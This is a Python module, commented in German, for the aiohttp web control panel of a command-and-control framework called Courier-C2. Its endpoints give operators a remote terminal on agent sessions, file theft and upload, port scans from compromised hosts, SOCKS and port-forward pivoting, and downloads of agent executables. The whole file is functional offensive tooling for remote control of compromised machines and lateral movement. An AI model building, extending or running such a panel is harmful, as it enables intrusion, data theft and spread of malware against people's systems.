"""aiohttp-Weboberflaeche fuer den Courier-C2.

Nur lokal gebunden, Token-Auth, WebSocket-Terminal, Dateien, Pivot (SOCKS/Forward)
und Scan. Der Hub bleibt UI-frei; hier liegt nur Verdrahtung.
"""
import asyncio
import base64
import os
import secrets

from aiohttp import web, WSMsgType

from .hub import Hub, UdpTransport, IcmpTransport
from .pivot import SocksServer, Forward

STATIC = os.path.join(os.path.dirname(__file__), "static")
MAX_UPLOAD = 64 << 20


def b64(d):
    return base64.b64encode(d).decode()


class App:
    def __init__(self, hub, token):
        self.hub, self.token = hub, token
        self.forwards = {}
        self.socks = None

    # ---------- Helfer ----------
    def session(self, short):
        s = self.hub.by_id(short) if short else None
        if not s:
            raise web.HTTPNotFound(text="unbekannte Session")
        return s

    async def pty_for(self, s):
        st = getattr(s, "pty", None)
        if st and not st.closed:
            return st
        st = await self.hub.open_pty(s)
        st.web = True
        st.paused = True          # erst senden, wenn der Client die ssid kennt
        s.pty = st
        return st

    # ---------- Seiten ----------
    async def index(self, req):
        return web.FileResponse(os.path.join(STATIC, "index.html"))

    async def ws(self, req):
        ws = web.WebSocketResponse(heartbeat=25)
        await ws.prepare(req)
        q = self.hub.subscribe()

        async def pump():
            while True:
                evt = await q.get()
                if evt.get("t") == "stream" and "d" in evt:
                    evt = dict(evt, d=b64(evt["d"]))
                await ws.send_json(evt)

        async def read():
            async for msg in ws:
                if msg.type != WSMsgType.TEXT:
                    continue
                try:
                    cmd = msg.json()
                except Exception:
                    continue
                s = self.hub.by_id(cmd.get("sid", ""))
                if not s:
                    continue
                if cmd.get("t") == "in":
                    st = getattr(s, "pty", None)
                    if st and not st.closed:
                        self.hub.write_stream(st, base64.b64decode(cmd.get("d", "")))
                elif cmd.get("t") == "close":
                    st = getattr(s, "pty", None)
                    if st:
                        self.hub.close_stream(st)
                elif cmd.get("t") == "ready":
                    st = getattr(s, "pty", None)
                    if st:
                        st.resume()

        tasks = [asyncio.create_task(pump()), asyncio.create_task(read())]
        try:
            await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED)
        finally:
            for t in tasks:
                t.cancel()
            self.hub.unsubscribe(q)
        return ws

    # ---------- REST ----------
    async def sessions(self, req):
        return web.json_response([s.info() for s in self.hub.sessions.values()])

    async def verb(self, req):
        body = await req.json()
        s = self.session(body.get("sid"))
        line = (body.get("line") or "").strip()
        if line:
            self.hub.verb(s, line)
        return web.json_response({"ok": True})

    async def pty(self, req):
        body = await req.json()
        s = self.session(body.get("sid"))
        st = await self.pty_for(s)
        return web.json_response({"ssid": st.sid, "sid": s.short})

    async def kill(self, req):
        s = self.session(req.query.get("sid"))
        await self.hub.drop(s)
        return web.json_response({"ok": True})

    async def download(self, req):
        s = self.session(req.query.get("sid"))
        path = req.query.get("path") or ""
        if not path:
            raise web.HTTPBadRequest(text="path fehlt")
        try:
            name, data = await self.hub.request_file(s, path, timeout=90)
        except Exception as exc:
            raise web.HTTPBadGateway(text=f"Download fehlgeschlagen: {exc}")
        return web.Response(body=data, headers={
            "Content-Type": "application/octet-stream",
            "Content-Disposition": f'attachment; filename="{name}"'})

    async def upload(self, req):
        s = self.session(req.query.get("sid"))
        form = await req.post()
        remote = (form.get("name") or "").strip()
        field = form.get("file")
        if not remote or field is None:
            raise web.HTTPBadRequest(text="name und file noetig")
        data = field.file.read()
        if len(data) > MAX_UPLOAD:
            raise web.HTTPRequestEntityTooLarge(MAX_UPLOAD, len(data))
        self.hub.push_file(s, os.path.basename(remote), data)
        return web.json_response({"ok": True, "size": len(data)})

    async def scan(self, req):
        body = await req.json()
        s = self.session(body.get("sid"))
        hosts = [h.strip() for h in
                 body.get("hosts", "").replace(",", " ").split() if h.strip()]
        ports = []
        for part in body.get("ports", "").replace(",", " ").split():
            if "-" in part:
                a, b = part.split("-", 1)
                ports += list(range(int(a), int(b) + 1))
            elif part.isdigit():
                ports.append(int(part))
        ports = ports[:2048]
        if not hosts or not ports:
            raise web.HTTPBadRequest(text="hosts/ports fehlen")
        asyncio.create_task(self.hub.scan(s, hosts, ports))
        return web.json_response({"ok": True, "probes": len(hosts) * len(ports)})

    # ---------- Pivot ----------
    async def socks_state(self, req):
        return web.json_response({
            "running": bool(self.socks and self.socks.running),
            "port": self.socks.port if self.socks else 0})

    async def socks_toggle(self, req):
        body = await req.json()
        if self.socks and self.socks.running:
            await self.socks.stop()
            self.socks = None
            return web.json_response({"running": False, "port": 0})
        s = self.session(body.get("sid"))
        port = int(body.get("port") or 1080)
        self.socks = SocksServer(self.hub, s, port)
        await self.socks.start()
        return web.json_response({"running": True, "port": self.socks.port})

    async def fwd_list(self, req):
        return web.json_response([
            {"name": k, "bind": v.bind_port, "target": v.target, "running": v.running}
            for k, v in self.forwards.items()])

    async def fwd_add(self, req):
        body = await req.json()
        s = self.session(body.get("sid"))
        name = (body.get("name") or secrets.token_hex(3)).strip()
        bind_port = int(body.get("bind") or 0)
        target = (body.get("target") or "").strip()
        if not target:
            raise web.HTTPBadRequest(text="target fehlt")
        fwd = Forward(self.hub, s, bind_port, target)
        await fwd.start()
        self.forwards[name] = fwd
        return web.json_response({"name": name, "bind": fwd.bind_port,
                                  "target": target, "running": True})

    async def fwd_del(self, req):
        fwd = self.forwards.pop(req.query.get("name"), None)
        if fwd:
            await fwd.stop()
        return web.json_response({"ok": bool(fwd)})

    async def agent(self, req):
        name = os.path.basename(req.match_info["name"])
        path = os.path.join(os.path.dirname(STATIC), "..", "dist", name)
        if not os.path.isfile(path):
            raise web.HTTPNotFound()
        return web.FileResponse(path)

    async def config(self, req):
        names = [n for n in ("cr.exe", "cr_x86.exe", "crl")
                 if os.path.isfile(os.path.join(os.path.dirname(STATIC), "..", "dist", n))]
        return web.json_response({
            "transport": self.hub.t.name,
            "agent_port": getattr(self.hub.t, "port", 0),
            "files": names})


def make_app(hub, token):
    app = App(hub, token)
    a = web.Application(client_max_size=MAX_UPLOAD + 4096)
    a["app"] = app

    @web.middleware
    async def auth(req, handler):
        public = req.path in ("/", "/ws") or req.path.startswith("/api/")
        if public or req.path.startswith("/static") or req.path.startswith("/agent/"):
            if req.query.get("token") == token:
                resp = await handler(req)
                resp.set_cookie("cr_token", token, httponly=True, samesite="Lax")
                return resp
            if req.cookies.get("cr_token") == token:
                return await handler(req)
            raise web.HTTPUnauthorized(text="Token fehlt")
        return await handler(req)

    a.middlewares.append(auth)
    a.router.add_get("/", app.index)
    a.router.add_get("/ws", app.ws)
    a.router.add_get("/api/sessions", app.sessions)
    a.router.add_get("/api/config", app.config)
    a.router.add_post("/api/verb", app.verb)
    a.router.add_post("/api/pty", app.pty)
    a.router.add_post("/api/kill", app.kill)
    a.router.add_get("/api/download", app.download)
    a.router.add_post("/api/upload", app.upload)
    a.router.add_post("/api/scan", app.scan)
    a.router.add_get("/api/socks", app.socks_state)
    a.router.add_post("/api/socks", app.socks_toggle)
    a.router.add_get("/api/forward", app.fwd_list)
    a.router.add_post("/api/forward", app.fwd_add)
    a.router.add_delete("/api/forward", app.fwd_del)
    a.router.add_get("/agent/{name}", app.agent)
    a.router.add_static("/static/", STATIC)
    return a
